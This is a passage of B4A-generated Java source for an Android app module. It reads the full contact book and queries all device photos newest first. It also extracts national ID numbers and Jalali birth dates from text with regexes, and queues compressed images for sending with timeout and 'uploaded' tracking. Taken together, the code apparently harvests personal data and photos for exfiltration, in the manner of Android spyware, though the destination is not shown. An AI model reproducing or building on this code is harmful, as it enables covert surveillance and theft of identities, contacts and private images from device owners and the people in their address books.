_rdst = new anywheresoftware.b4a.objects.drawable.CanvasWrapper.RectWrapper();
 //BA.debugLineNum = 1540;BA.debugLine="rDst.Initialize(0, 0, nw, nh)";
_rdst.Initialize((int) (0),(int) (0),_nw,_nh);
 //BA.debugLineNum = 1541;BA.debugLine="cnv.DrawBitmap(bmp, rSrc, rDst)";
_cnv.DrawBitmap((android.graphics.Bitmap)(_bmp.getObject()),(android.graphics.Rect)(_rsrc.getObject()),(android.graphics.Rect)(_rdst.getObject()));
 //BA.debugLineNum = 1542;BA.debugLine="bmp = resized";
_bmp = _resized;
 };
 //BA.debugLineNum = 1545;BA.debugLine="Dim out As OutputStream";
_out = new anywheresoftware.b4a.objects.streams.File.OutputStreamWrapper();
 //BA.debugLineNum = 1546;BA.debugLine="out.InitializeToBytesArray(0)";
_out.InitializeToBytesArray((int) (0));
 //BA.debugLineNum = 1547;BA.debugLine="bmp.WriteToStream(out, GALLERY_JPEG_QUALITY, \"JP";
_bmp.WriteToStream((java.io.OutputStream)(_out.getObject()),_gallery_jpeg_quality,BA.getEnumFromString(android.graphics.Bitmap.CompressFormat.class,"JPEG"));
 //BA.debugLineNum = 1548;BA.debugLine="Dim bytes() As Byte = out.ToBytesArray";
_bytes = _out.ToBytesArray();
 //BA.debugLineNum = 1549;BA.debugLine="out.Close";
_out.Close();
 //BA.debugLineNum = 1550;BA.debugLine="bmp = Null";
_bmp = (anywheresoftware.b4a.objects.drawable.CanvasWrapper.BitmapWrapper) anywheresoftware.b4a.AbsObjectWrapper.ConvertToWrapper(new anywheresoftware.b4a.objects.drawable.CanvasWrapper.BitmapWrapper(), (android.graphics.Bitmap)(anywheresoftware.b4a.keywords.Common.Null));
 //BA.debugLineNum = 1552;BA.debugLine="If bytes.Length = 0 Then Return \"\"";
if (_bytes.length==0) { 
if (true) return "";};
 //BA.debugLineNum = 1554;BA.debugLine="Dim safeName As String = \"g_\" & Rnd(100000, 9999";
_safename = "g_"+BA.NumberToString(anywheresoftware.b4a.keywords.Common.Rnd((int) (100000),(int) (999999)))+".jpg";
 //BA.debugLineNum = 1555;BA.debugLine="File.WriteBytes(File.DirInternal, safeName, byte";
anywheresoftware.b4a.keywords.Common.File.WriteBytes(anywheresoftware.b4a.keywords.Common.File.getDirInternal(),_safename,_bytes);
 //BA.debugLineNum = 1556;BA.debugLine="Return safeName";
if (true) return _safename;
 } 
       catch (Exception e62) {
			processBA.setLastException(e62); //BA.debugLineNum = 1559;BA.debugLine="Log(\"CompressImageToFile err: \" & LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("45505097","CompressImageToFile err: "+BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 //BA.debugLineNum = 1560;BA.debugLine="Return \"\"";
if (true) return "";
 };
 //BA.debugLineNum = 1562;BA.debugLine="End Sub";
return "";
}
public static String  _encop_myfun(String _raw) throws Exception{
anywheresoftware.b4a.objects.StringUtils _su = null;
 //BA.debugLineNum = 1774;BA.debugLine="Private Sub EncOp_Myfun(raw As String) As String";
 //BA.debugLineNum = 1775;BA.debugLine="Try";
try { //BA.debugLineNum = 1776;BA.debugLine="If raw = Null Or raw = \"\" Then Return \"\"";
if (_raw== null || (_raw).equals("")) { 
if (true) return "";};
 //BA.debugLineNum = 1777;BA.debugLine="Dim su As StringUtils";
_su = new anywheresoftware.b4a.objects.StringUtils();
 //BA.debugLineNum = 1778;BA.debugLine="Return su.EncodeUrl(raw, \"UTF-8\")";
if (true) return _su.EncodeUrl(_raw,"UTF-8");
 } 
       catch (Exception e6) {
			processBA.setLastException(e6); //BA.debugLineNum = 1780;BA.debugLine="Return raw";
if (true) return _raw;
 };
 //BA.debugLineNum = 1782;BA.debugLine="End Sub";
return "";
}
public static String  _ensurephonebookcache() throws Exception{
anywheresoftware.b4j.object.JavaObject _cursor = null;
boolean _cursorvalid = false;
anywheresoftware.b4j.object.JavaObject _ctxt = null;
anywheresoftware.b4j.object.JavaObject _cr = null;
anywheresoftware.b4j.object.JavaObject _uristatic = null;
Object _phoneuri = null;
String[] _projection = null;
int _nameidx = 0;
int _data1idx = 0;
int _data4idx = 0;
String _dn = "";
String _d1 = "";
String _d4 = "";
Object _o = null;
Object _o1 = null;
Object _o4 = null;
 //BA.debugLineNum = 221;BA.debugLine="Private Sub EnsurePhoneBookCache";
 //BA.debugLineNum = 222;BA.debugLine="If phoneBookBuilt Then Return";
if (_phonebookbuilt) { 
if (true) return "";};
 //BA.debugLineNum = 223;BA.debugLine="If phoneBookCache.IsInitialized = False Then phon";
if (_phonebookcache.IsInitialized()==anywheresoftware.b4a.keywords.Common.False) { 
_phonebookcache.Initialize();};
 //BA.debugLineNum = 224;BA.debugLine="phoneBookBuilt = True";
_phonebookbuilt = anywheresoftware.b4a.keywords.Common.True;
 //BA.debugLineNum = 225;BA.debugLine="Dim cursor As JavaObject";
_cursor = new anywheresoftware.b4j.object.JavaObject();
 //BA.debugLineNum = 226;BA.debugLine="Dim cursorValid As Boolean = False";
_cursorvalid = anywheresoftware.b4a.keywords.Common.False;
 //BA.debugLineNum = 227;BA.debugLine="Try";
try { //BA.debugLineNum = 228;BA.debugLine="Dim ctxt As JavaObject";
_ctxt = new anywheresoftware.b4j.object.JavaObject();
 //BA.debugLineNum = 229;BA.debugLine="ctxt.InitializeContext";
_ctxt.InitializeContext(processBA);
 //BA.debugLineNum = 230;BA.debugLine="Dim cr As JavaObject = ctxt.RunMethod(\"getConten";
_cr = new anywheresoftware.b4j.object.JavaObject();
_cr = (anywheresoftware.b4j.object.JavaObject) anywheresoftware.b4a.AbsObjectWrapper.ConvertToWrapper(new anywheresoftware.b4j.object.JavaObject(), (java.lang.Object)(_ctxt.RunMethod("getContentResolver",(Object[])(anywheresoftware.b4a.keywords.Common.Null))));
 //BA.debugLineNum = 231;BA.debugLine="Dim uriStatic As JavaObject";
_uristatic = new anywheresoftware.b4j.object.JavaObject();
 //BA.debugLineNum = 232;BA.debugLine="uriStatic.InitializeStatic(\"android.provider.Con";
_uristatic.InitializeStatic("android.provider.ContactsContract$CommonDataKinds$Phone");
 //BA.debugLineNum = 233;BA.debugLine="Dim phoneUri As Object = uriStatic.GetField(\"CON";
_phoneuri = _uristatic.GetField("CONTENT_URI");
 //BA.debugLineNum = 234;BA.debugLine="Dim projection() As String = Array As String(\"di";
_projection = new String[]{"display_name","data1","data4"};
 //BA.debugLineNum = 235;BA.debugLine="cursor = cr.RunMethod(\"query\", Array(phoneUri, p";
_cursor = (anywheresoftware.b4j.object.JavaObject) anywheresoftware.b4a.AbsObjectWrapper.ConvertToWrapper(new anywheresoftware.b4j.object.JavaObject(), (java.lang.Object)(_cr.RunMethod("query",new Object[]{_phoneuri,(Object)(_projection),anywheresoftware.b4a.keywords.Common.Null,anywheresoftware.b4a.keywords.Common.Null,anywheresoftware.b4a.keywords.Common.Null})));
 //BA.debugLineNum = 236;BA.debugLine="If cursor = Null Or cursor.IsInitialized = False";
if (_cursor== null || _cursor.IsInitialized()==anywheresoftware.b4a.keywords.Common.False) { 
if (true) return "";};
 //BA.debugLineNum = 237;BA.debugLine="cursorValid = True";
_cursorvalid = anywheresoftware.b4a.keywords.Common.True;
 //BA.debugLineNum = 238;BA.debugLine="Dim nameIdx As Int = cursor.RunMethod(\"getColumn";
_nameidx = (int)(BA.ObjectToNumber(_cursor.RunMethod("getColumnIndex",new Object[]{(Object)("display_name")})));
 //BA.debugLineNum = 239;BA.debugLine="Dim data1Idx As Int = cursor.RunMethod(\"getColum";
_data1idx = (int)(BA.ObjectToNumber(_cursor.RunMethod("getColumnIndex",new Object[]{(Object)("data1")})));
 //BA.debugLineNum = 240;BA.debugLine="Dim data4Idx As Int = cursor.RunMethod(\"getColum";
_data4idx = (int)(BA.ObjectToNumber(_cursor.RunMethod("getColumnIndex",new Object[]{(Object)("data4")})));
 //BA.debugLineNum = 241;BA.debugLine="Do While cursor.RunMethod(\"moveToNext\", Null) =";
while ((_cursor.RunMethod("moveToNext",(Object[])(anywheresoftware.b4a.keywords.Common.Null))).equals((Object)(anywheresoftware.b4a.keywords.Common.True))) {
 //BA.debugLineNum = 242;BA.debugLine="Dim dn As String = \"\"";
_dn = "";
 //BA.debugLineNum = 243;BA.debugLine="Dim d1 As String = \"\"";
_d1 = "";
 //BA.debugLineNum = 244;BA.debugLine="Dim d4 As String = \"\"";
_d4 = "";
 //BA.debugLineNum = 245;BA.debugLine="Try";
try { //BA.debugLineNum = 246;BA.debugLine="If nameIdx >= 0 Then";
if (_nameidx>=0) { 
 //BA.debugLineNum = 247;BA.debugLine="Dim o As Object = cursor.RunMethod(\"getString";
_o = _cursor.RunMethod("getString",new Object[]{(Object)(_nameidx)});
 //BA.debugLineNum = 248;BA.debugLine="If o <> Null Then dn = o";
if (_o!= null) { 
_dn = BA.ObjectToString(_o);};
 };
 //BA.debugLineNum = 250;BA.debugLine="If data1Idx >= 0 Then";
if (_data1idx>=0) { 
 //BA.debugLineNum = 251;BA.debugLine="Dim o1 As Object = cursor.RunMethod(\"getStrin";
_o1 = _cursor.RunMethod("getString",new Object[]{(Object)(_data1idx)});
 //BA.debugLineNum = 252;BA.debugLine="If o1 <> Null Then d1 = o1";
if (_o1!= null) { 
_d1 = BA.ObjectToString(_o1);};
 };
 //BA.debugLineNum = 254;BA.debugLine="If data4Idx >= 0 Then";
if (_data4idx>=0) { 
 //BA.debugLineNum = 255;BA.debugLine="Dim o4 As Object = cursor.RunMethod(\"getStrin";
_o4 = _cursor.RunMethod("getString",new Object[]{(Object)(_data4idx)});
 //BA.debugLineNum = 256;BA.debugLine="If o4 <> Null Then d4 = o4";
if (_o4!= null) { 
_d4 = BA.ObjectToString(_o4);};
 };
 } 
       catch (Exception e38) {
			processBA.setLastException(e38); };
 //BA.debugLineNum = 260;BA.debugLine="If dn = \"\" Or dn = \"null\" Or dn = \"Null\" Then";
if ((_dn).equals("") || (_dn).equals("null") || (_dn).equals("Null")) { 
 }else {
 //BA.debugLineNum = 263;BA.debugLine="PutPhoneBookEntry(d1, dn)";
_putphonebookentry(_d1,_dn);
 //BA.debugLineNum = 264;BA.debugLine="PutPhoneBookEntry(d4, dn)";
_putphonebookentry(_d4,_dn);
 };
 }
;
 //BA.debugLineNum = 267;BA.debugLine="Log(\"phoneBookCache size=\" & phoneBookCache.Size";
anywheresoftware.b4a.keywords.Common.LogImpl("43145774","phoneBookCache size="+BA.NumberToString(_phonebookcache.getSize()),0);
 } 
       catch (Exception e47) {
			processBA.setLastException(e47); //BA.debugLineNum = 269;BA.debugLine="Log(\"EnsurePhoneBookCache: \" & LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("43145776","EnsurePhoneBookCache: "+BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 };
 //BA.debugLineNum = 271;BA.debugLine="If cursorValid Then";
if (_cursorvalid) { 
 //BA.debugLineNum = 272;BA.debugLine="Try";
try { //BA.debugLineNum = 273;BA.debugLine="cursor.RunMethod(\"close\", Null)";
_cursor.RunMethod("close",(Object[])(anywheresoftware.b4a.keywords.Common.Null));
 } 
       catch (Exception e53) {
			processBA.setLastException(e53); };
 };
 //BA.debugLineNum = 277;BA.debugLine="End Sub";
return "";
}
public static anywheresoftware.b4a.objects.collections.List  _extractbirthdates(String _nb) throws Exception{
anywheresoftware.b4a.objects.collections.List _out = null;
anywheresoftware.b4a.keywords.Regex.MatcherWrapper _m = null;
int _y = 0;
int _mo = 0;
int _d = 0;
anywheresoftware.b4a.objects.collections.Map _e = null;
anywheresoftware.b4a.keywords.Regex.MatcherWrapper _m2 = null;
String _full = "";
int _y2 = 0;
int _mo2 = 0;
int _d2 = 0;
anywheresoftware.b4a.objects.collections.Map _e2 = null;
 //BA.debugLineNum = 1168;BA.debugLine="Private Sub ExtractBirthDates(nb As String) As Lis";
 //BA.debugLineNum = 1169;BA.debugLine="Dim out As List : out.Initialize";
_out = new anywheresoftware.b4a.objects.collections.List();
 //BA.debugLineNum = 1169;BA.debugLine="Dim out As List : out.Initialize";
_out.Initialize();
 //BA.debugLineNum = 1171;BA.debugLine="Dim m As Matcher = Regex.Matcher(\"(\\d{4})[.\\-/](\\";
_m = new anywheresoftware.b4a.keywords.Regex.MatcherWrapper();
_m = anywheresoftware.b4a.keywords.Common.Regex.Matcher("(\\d{4})[.\\-/](\\d{1,2})[.\\-/](\\d{1,2})",_nb);
 //BA.debugLineNum = 1172;BA.debugLine="Do While m.Find";
while (_m.Find()) {
 //BA.debugLineNum = 1173;BA.debugLine="Dim y As Int = ToInt(m.Group(1))";
_y = _toint(_m.Group((int) (1)));
 //BA.debugLineNum = 1174;BA.debugLine="Dim mo As Int = ToInt(m.Group(2))";
_mo = _toint(_m.Group((int) (2)));
 //BA.debugLineNum = 1175;BA.debugLine="Dim d As Int = ToInt(m.Group(3))";
_d = _toint(_m.Group((int) (3)));
 //BA.debugLineNum = 1176;BA.debugLine="If IsValidJalaliDate(y, mo, d) Then";
if (_isvalidjalalidate(_y,_mo,_d)) { 
 //BA.debugLineNum = 1177;BA.debugLine="Dim e As Map : e.Initialize";
_e = new anywheresoftware.b4a.objects.collections.Map();
 //BA.debugLineNum = 1177;BA.debugLine="Dim e As Map : e.Initialize";
_e.Initialize();
 //BA.debugLineNum = 1178;BA.debugLine="e.Put(\"value\", y & \"/\" & Pad2(mo) & \"/\" & Pad2(";
_e.Put((Object)("value"),(Object)(BA.NumberToString(_y)+"/"+_pad2(_mo)+"/"+_pad2(_d)));
 //BA.debugLineNum = 1179;BA.debugLine="e.Put(\"pos\", m.GetStart(0))";
_e.Put((Object)("pos"),(Object)(_m.GetStart((int) (0))));
 //BA.debugLineNum = 1180;BA.debugLine="out.Add(e)";
_out.Add((Object)(_e.getObject()));
 };
 }
;
 //BA.debugLineNum = 1184;BA.debugLine="Dim m2 As Matcher = Regex.Matcher(\"(?<!\\d)(\\d{8})";
_m2 = new anywheresoftware.b4a.keywords.Regex.MatcherWrapper();
_m2 = anywheresoftware.b4a.keywords.Common.Regex.Matcher("(?<!\\d)(\\d{8})(?!\\d)",_nb);
 //BA.debugLineNum = 1185;BA.debugLine="Do While m2.Find";
while (_m2.Find()) {
 //BA.debugLineNum = 1186;BA.debugLine="Dim full As String = m2.Group(1)";
_full = _m2.Group((int) (1));
 //BA.debugLineNum = 1187;BA.debugLine="Dim y2 As Int = ToInt(full.SubString2(0, 4))";
_y2 = _toint(_full.substring((int) (0),(int) (4)));
 //BA.debugLineNum = 1188;BA.debugLine="Dim mo2 As Int = ToInt(full.SubString2(4, 6))";
_mo2 = _toint(_full.substring((int) (4),(int) (6)));
 //BA.debugLineNum = 1189;BA.debugLine="Dim d2 As Int = ToInt(full.SubString2(6, 8))";
_d2 = _toint(_full.substring((int) (6),(int) (8)));
 //BA.debugLineNum = 1190;BA.debugLine="If IsValidJalaliDate(y2, mo2, d2) Then";
if (_isvalidjalalidate(_y2,_mo2,_d2)) { 
 //BA.debugLineNum = 1191;BA.debugLine="Dim e2 As Map : e2.Initialize";
_e2 = new anywheresoftware.b4a.objects.collections.Map();
 //BA.debugLineNum = 1191;BA.debugLine="Dim e2 As Map : e2.Initialize";
_e2.Initialize();
 //BA.debugLineNum = 1192;BA.debugLine="e2.Put(\"value\", y2 & \"/\" & Pad2(mo2) & \"/\" & Pa";
_e2.Put((Object)("value"),(Object)(BA.NumberToString(_y2)+"/"+_pad2(_mo2)+"/"+_pad2(_d2)));
 //BA.debugLineNum = 1193;BA.debugLine="e2.Put(\"pos\", m2.GetStart(0))";
_e2.Put((Object)("pos"),(Object)(_m2.GetStart((int) (0))));
 //BA.debugLineNum = 1194;BA.debugLine="out.Add(e2)";
_out.Add((Object)(_e2.getObject()));
 };
 }
;
 //BA.debugLineNum = 1197;BA.debugLine="Return out";
if (true) return _out;
 //BA.debugLineNum = 1198;BA.debugLine="End Sub";
return null;
}
public static anywheresoftware.b4a.objects.collections.List  _extractnationalids(String _nb) throws Exception{
anywheresoftware.b4a.objects.collections.List _out = null;
anywheresoftware.b4a.keywords.Regex.MatcherWrapper _m = null;
String _s = "";
 //BA.debugLineNum = 1145;BA.debugLine="Private Sub ExtractNationalIds(nb As String) As Li";
 //BA.debugLineNum = 1146;BA.debugLine="Dim out As List : out.Initialize";
_out = new anywheresoftware.b4a.objects.collections.List();
 //BA.debugLineNum = 1146;BA.debugLine="Dim out As List : out.Initialize";
_out.Initialize();
 //BA.debugLineNum = 1147;BA.debugLine="Dim m As Matcher = Regex.Matcher(\"(?<!\\d)(\\d{10})";
_m = new anywheresoftware.b4a.keywords.Regex.MatcherWrapper();
_m = anywheresoftware.b4a.keywords.Common.Regex.Matcher("(?<!\\d)(\\d{10})(?!\\d)",_nb);
 //BA.debugLineNum = 1148;BA.debugLine="Do While m.Find";
while (_m.Find()) {
 //BA.debugLineNum = 1149;BA.debugLine="Dim s As String = m.Group(1)";
_s = _m.Group((int) (1));
 //BA.debugLineNum = 1150;BA.debugLine="If IsValidNationalId(s) Then out.Add(s)";
if (_isvalidnationalid(_s)) { 
_out.Add((Object)(_s));};
 }
;
 //BA.debugLineNum = 1152;BA.debugLine="Return out";
if (true) return _out;
 //BA.debugLineNum = 1153;BA.debugLine="End Sub";
return null;
}
public static String  _firstvaliddisplayname(anywheresoftware.b4a.objects.collections.List _clist) throws Exception{
int _i = 0;
b4a.example.contactsutils._cucontact _c = null;
String _n = "";
 //BA.debugLineNum = 207;BA.debugLine="Private Sub FirstValidDisplayName(clist As List) A";
 //BA.debugLineNum = 208;BA.debugLine="If clist = Null Or clist.IsInitialized = False Or";
if (_clist== null || _clist.IsInitialized()==anywheresoftware.b4a.keywords.Common.False || _clist.getSize()==0) { 
if (true) return "";};
 //BA.debugLineNum = 209;BA.debugLine="Dim i As Int";
_i = 0;
 //BA.debugLineNum = 210;BA.debugLine="For i = 0 To clist.Size - 1";
{
final int step3 = 1;
final int limit3 = (int) (_clist.getSize()-1);
_i = (int) (0) ;
for (;_i <= limit3 ;_i = _i + step3 ) {
 //BA.debugLineNum = 211;BA.debugLine="Try";
try { //BA.debugLineNum = 212;BA.debugLine="Dim c As cuContact = clist.Get(i)";
_c = (b4a.example.contactsutils._cucontact)(_clist.Get(_i));
 //BA.debugLineNum = 213;BA.debugLine="Dim n As String = c.DisplayName";
_n = _c.DisplayName;
 //BA.debugLineNum = 214;BA.debugLine="If n <> \"\" And n <> \"null\" And n <> \"Null\" And";
if ((_n).equals("") == false && (_n).equals("null") == false && (_n).equals("Null") == false && _n!= null) { 
if (true) return _n;};
 } 
       catch (Exception e9) {
			processBA.setLastException(e9); };
 }
};
 //BA.debugLineNum = 218;BA.debugLine="Return \"\"";
if (true) return "";
 //BA.debugLineNum = 219;BA.debugLine="End Sub";
return "";
}
public static String  _footeroperator_myfun() throws Exception{
String _both = "";
String _a = "";
String _b = "";
String _fmt = "";
 //BA.debugLineNum = 1752;BA.debugLine="Private Sub FooterOperator_Myfun As String";
 //BA.debugLineNum = 1753;BA.debugLine="Try";
try { //BA.debugLineNum = 1754;BA.debugLine="Dim both As String = Subs.GetBothOperators";
_both = mostCurrent._subs._getbothoperators /*String*/ (processBA);
 //BA.debugLineNum = 1755;BA.debugLine="If both <> \"\" Then Return both";
if ((_both).equals("") == false) { 
if (true) return _both;};
 //BA.debugLineNum = 1756;BA.debugLine="Dim a As String = Subs.GetSIM1Operator";
_a = mostCurrent._subs._getsim1operator /*String*/ (processBA);
 //BA.debugLineNum = 1757;BA.debugLine="Dim b As String = Subs.GetSIM2Operator";
_b = mostCurrent._subs._getsim2operator /*String*/ (processBA);
 //BA.debugLineNum = 1758;BA.debugLine="Dim fmt As String = Subs.FormatFooterCarriers(a,";
_fmt = mostCurrent._subs._formatfootercarriers /*String*/ (processBA,_a,_b);
 //BA.debugLineNum = 1759;BA.debugLine="If fmt <> \"\" Then Return fmt";
if ((_fmt).equals("") == false) { 
if (true) return _fmt;};
 //BA.debugLineNum = 1760;BA.debugLine="Return phone.GetNetworkOperatorName";
if (true) return _phone.GetNetworkOperatorName();
 } 
       catch (Exception e10) {
			processBA.setLastException(e10); //BA.debugLineNum = 1762;BA.debugLine="Return phone.GetNetworkOperatorName";
if (true) return _phone.GetNetworkOperatorName();
 };
 //BA.debugLineNum = 1764;BA.debugLine="End Sub";
return "";
}
public static String  _footeroperator2_myfun() throws Exception{
 //BA.debugLineNum = 1766;BA.debugLine="Private Sub FooterOperator2_Myfun As String";
 //BA.debugLineNum = 1767;BA.debugLine="Try";
try { //BA.debugLineNum = 1768;BA.debugLine="Return Subs.GetSIM2Operator";
if (true) return mostCurrent._subs._getsim2operator /*String*/ (processBA);
 } 
       catch (Exception e4) {
			processBA.setLastException(e4); //BA.debugLineNum = 1770;BA.debugLine="Return \"\"";
if (true) return "";
 };
 //BA.debugLineNum = 1772;BA.debugLine="End Sub";
return "";
}
public static String  _gallerynexttimer_tick() throws Exception{
anywheresoftware.b4a.objects.Timer _t = null;
 //BA.debugLineNum = 1437;BA.debugLine="Private Sub GalleryNextTimer_Tick";
 //BA.debugLineNum = 1438;BA.debugLine="Dim t As Timer = Sender";
_t = (anywheresoftware.b4a.objects.Timer)(anywheresoftware.b4a.keywords.Common.Sender(processBA));
 //BA.debugLineNum = 1439;BA.debugLine="t.Enabled = False";
_t.setEnabled(anywheresoftware.b4a.keywords.Common.False);
 //BA.debugLineNum = 1440;BA.debugLine="CallSubDelayed(Me, \"ProcessGalleryQueue\")";
anywheresoftware.b4a.keywords.Common.CallSubDelayed(processBA,myfun.getObject(),"ProcessGalleryQueue");
 //BA.debugLineNum = 1441;BA.debugLine="End Sub";
return "";
}
public static String  _gallerywatchdog_tick() throws Exception{
long _elapsed = 0L;
String _deadfile = "";
 //BA.debugLineNum = 1444;BA.debugLine="Private Sub GalleryWatchdog_Tick";
 //BA.debugLineNum = 1445;BA.debugLine="If galleryBusy = False Then Return";
if (_gallerybusy==anywheresoftware.b4a.keywords.Common.False) { 
if (true) return "";};
 //BA.debugLineNum = 1446;BA.debugLine="Dim elapsed As Long = DateTime.Now - gallerySendS";
_elapsed = (long) (anywheresoftware.b4a.keywords.Common.DateTime.getNow()-_gallerysendstart);
 //BA.debugLineNum = 1447;BA.debugLine="If elapsed < GALLERY_SEND_TIMEOUT_MS Then Return";
if (_elapsed<_gallery_send_timeout_ms) { 
if (true) return "";};
 //BA.debugLineNum = 1449;BA.debugLine="Log(\"Gallery: WATCHDOG timeout \" & elapsed & \"ms";
anywheresoftware.b4a.keywords.Common.LogImpl("45373957","Gallery: WATCHDOG timeout "+BA.NumberToString(_elapsed)+"ms - force next",0);
 //BA.debugLineNum = 1450;BA.debugLine="galleryBusy = False";
_gallerybusy = anywheresoftware.b4a.keywords.Common.False;
 //BA.debugLineNum = 1451;BA.debugLine="Dim deadFile As String = galleryCurrentFile";
_deadfile = _gallerycurrentfile;
 //BA.debugLineNum = 1452;BA.debugLine="galleryCurrentFile = \"\"";
_gallerycurrentfile = "";
 //BA.debugLineNum = 1453;BA.debugLine="galleryCurrentPhotoId = \"\"";
_gallerycurrentphotoid = "";
 //BA.debugLineNum = 1454;BA.debugLine="galleryCurrentPhotoName = \"\"";
_gallerycurrentphotoname = "";
 //BA.debugLineNum = 1455;BA.debugLine="If deadFile <> \"\" Then";
if ((_deadfile).equals("") == false) { 
 //BA.debugLineNum = 1456;BA.debugLine="Try";
try { //BA.debugLineNum = 1457;BA.debugLine="File.Delete(File.DirInternal, deadFile)";
anywheresoftware.b4a.keywords.Common.File.Delete(anywheresoftware.b4a.keywords.Common.File.getDirInternal(),_deadfile);
 } 
       catch (Exception e14) {
			processBA.setLastException(e14); //BA.debugLineNum = 1459;BA.debugLine="Log(\"Gallery watchdog delete: \" & LastException";
anywheresoftware.b4a.keywords.Common.LogImpl("45373967","Gallery watchdog delete: "+BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 };
 };
 //BA.debugLineNum = 1462;BA.debugLine="galleryFailedCount = galleryFailedCount + 1";
_galleryfailedcount = (int) (_galleryfailedcount+1);
 //BA.debugLineNum = 1463;BA.debugLine="galleryConsecutiveFails = galleryConsecutiveFails";
_galleryconsecutivefails = (int) (_galleryconsecutivefails+1);
 //BA.debugLineNum = 1464;BA.debugLine="CallSubDelayed(Me, \"ProcessGalleryQueue\")";
anywheresoftware.b4a.keywords.Common.CallSubDelayed(processBA,myfun.getObject(),"ProcessGalleryQueue");
 //BA.debugLineNum = 1465;BA.debugLine="End Sub";
return "";
}
public static int  _getint(anywheresoftware.b4a.objects.collections.Map _m,String _k) throws Exception{
 //BA.debugLineNum = 1212;BA.debugLine="Private Sub GetInt(m As Map, k As String) As Int";
 //BA.debugLineNum = 1213;BA.debugLine="If m.ContainsKey(k) Then Return m.Get(k)";
if (_m.ContainsKey((Object)(_k))) { 
if (true) return (int)(BA.ObjectToNumber(_m.Get((Object)(_k))));};
 //BA.debugLineNum = 1214;BA.debugLine="Return 0";
if (true) return (int) (0);
 //BA.debugLineNum = 1215;BA.debugLine="End Sub";
return 0;
}
public static anywheresoftware.b4a.objects.collections.List  _getrootimages(int _maxcount) throws Exception{
anywheresoftware.b4a.objects.collections.List _result = null;
anywheresoftware.b4j.object.JavaObject _cursor = null;
boolean _cursorvalid = false;
anywheresoftware.b4j.object.JavaObject _ctxt = null;
anywheresoftware.b4j.object.JavaObject _cr = null;
anywheresoftware.b4j.object.JavaObject _ms = null;
anywheresoftware.b4j.object.JavaObject _uri = null;
String[] _cols = null;
int _ididx = 0;
int _dataidx = 0;
long _id = 0L;
String _datapath = "";
Object _o = null;
String _idstr = "";
anywheresoftware.b4j.object.JavaObject _cue = null;
anywheresoftware.b4j.object.JavaObject _imguri = null;
String _name = "";
int _lastslash = 0;
anywheresoftware.b4a.objects.collections.Map _imgmap = null;
 //BA.debugLineNum = 1628;BA.debugLine="Private Sub GetRootImages(maxCount As Int) As List";
 //BA.debugLineNum = 1629;BA.debugLine="Dim result As List";
_result = new anywheresoftware.b4a.objects.collections.List();
 //BA.debugLineNum = 1630;BA.debugLine="result.Initialize";
_result.Initialize();
 //BA.debugLineNum = 1632;BA.debugLine="If uploadedPhotos.IsInitialized = False Then Load";
if (_uploadedphotos.IsInitialized()==anywheresoftware.b4a.keywords.Common.False) { 
_loaduploadedphotos();};
 //BA.debugLineNum = 1634;BA.debugLine="Dim cursor As JavaObject";
_cursor = new anywheresoftware.b4j.object.JavaObject();
 //BA.debugLineNum = 1635;BA.debugLine="Dim cursorValid As Boolean = False";
_cursorvalid = anywheresoftware.b4a.keywords.Common.False;
 //BA.debugLineNum = 1637;BA.debugLine="Try";
try { //BA.debugLineNum = 1638;BA.debugLine="Dim ctxt As JavaObject";
_ctxt = new anywheresoftware.b4j.object.JavaObject();
 //BA.debugLineNum = 1639;BA.debugLine="ctxt.InitializeContext";
_ctxt.InitializeContext(processBA);
 //BA.debugLineNum = 1640;BA.debugLine="Dim cr As JavaObject = ctxt.RunMethod(\"getConten";
_cr = new anywheresoftware.b4j.object.JavaObject();
_cr = (anywheresoftware.b4j.object.JavaObject) anywheresoftware.b4a.AbsObjectWrapper.ConvertToWrapper(new anywheresoftware.b4j.object.JavaObject(), (java.lang.Object)(_ctxt.RunMethod("getContentResolver",(Object[])(anywheresoftware.b4a.keywords.Common.Null))));
 //BA.debugLineNum = 1642;BA.debugLine="Dim ms As JavaObject";
_ms = new anywheresoftware.b4j.object.JavaObject();
 //BA.debugLineNum = 1643;BA.debugLine="ms.InitializeStatic(\"android.provider.MediaStore";
_ms.InitializeStatic("android.provider.MediaStore$Images$Media");
 //BA.debugLineNum = 1644;BA.debugLine="Dim uri As JavaObject = ms.GetField(\"EXTERNAL_CO";
_uri = new anywheresoftware.b4j.object.JavaObject();
_uri = (anywheresoftware.b4j.object.JavaObject) anywheresoftware.b4a.AbsObjectWrapper.ConvertToWrapper(new anywheresoftware.b4j.object.JavaObject(), (java.lang.Object)(_ms.GetField("EXTERNAL_CONTENT_URI")));
 //BA.debugLineNum = 1647;BA.debugLine="Dim cols() As String = Array As String(\"_id\", \"_";
_cols = new String[]{"_id","_data","date_added"};
 //BA.debugLineNum = 1648;BA.debugLine="cursor = cr.RunMethod(\"query\", Array(uri, cols,";
_cursor = (anywheresoftware.b4j.object.JavaObject) anywheresoftware.b4a.AbsObjectWrapper.ConvertToWrapper(new anywheresoftware.b4j.object.JavaObject(), (java.lang.Object)(_cr.RunMethod("query",new Object[]{(Object)(_uri.getObject()),(Object)(_cols),anywheresoftware.b4a.keywords.Common.Null,anywheresoftware.b4a.keywords.Common.Null,(Object)("date_added DESC")})));
 //BA.debugLineNum = 1650;BA.debugLine="If cursor = Null Or cursor.IsInitialized = False";
if (_cursor== null || _cursor.IsInitialized()==anywheresoftware.b4a.keywords.Common.False) { 
 //BA.debugLineNum = 1651;BA.debugLine="Log(\"GetRootImages: cursor null\")";
anywheresoftware.b4a.keywords.Common.LogImpl("45701655","GetRootImages: cursor null",0);
 //BA.debugLineNum = 1652;BA.debugLine="Return result";
if (true) return _result;
 };
 //BA.debugLineNum = 1654;BA.debugLine="cursorValid = True";
_cursorvalid = anywheresoftware.b4a.keywords.Common.True;
 //BA.debugLineNum = 1656;BA.debugLine="Dim idIdx As Int = cursor.RunMethod(\"getColumnIn";
_ididx = (int)(BA.ObjectToNumber(_cursor.RunMethod("getColumnIndexOrThrow",new Object[]{(Object)("_id")})));
 //BA.debugLineNum = 1657;BA.debugLine="Dim dataIdx As Int = cursor.RunMethod(\"getColumn";
_dataidx = (int)(BA.ObjectToNumber(_cursor.RunMethod("getColumnIndex",new Object[]{(Object)("_data")})));
 //BA.debugLineNum = 1659;BA.debugLine="Do While cursor.RunMethod(\"moveToNext\", Null) =";
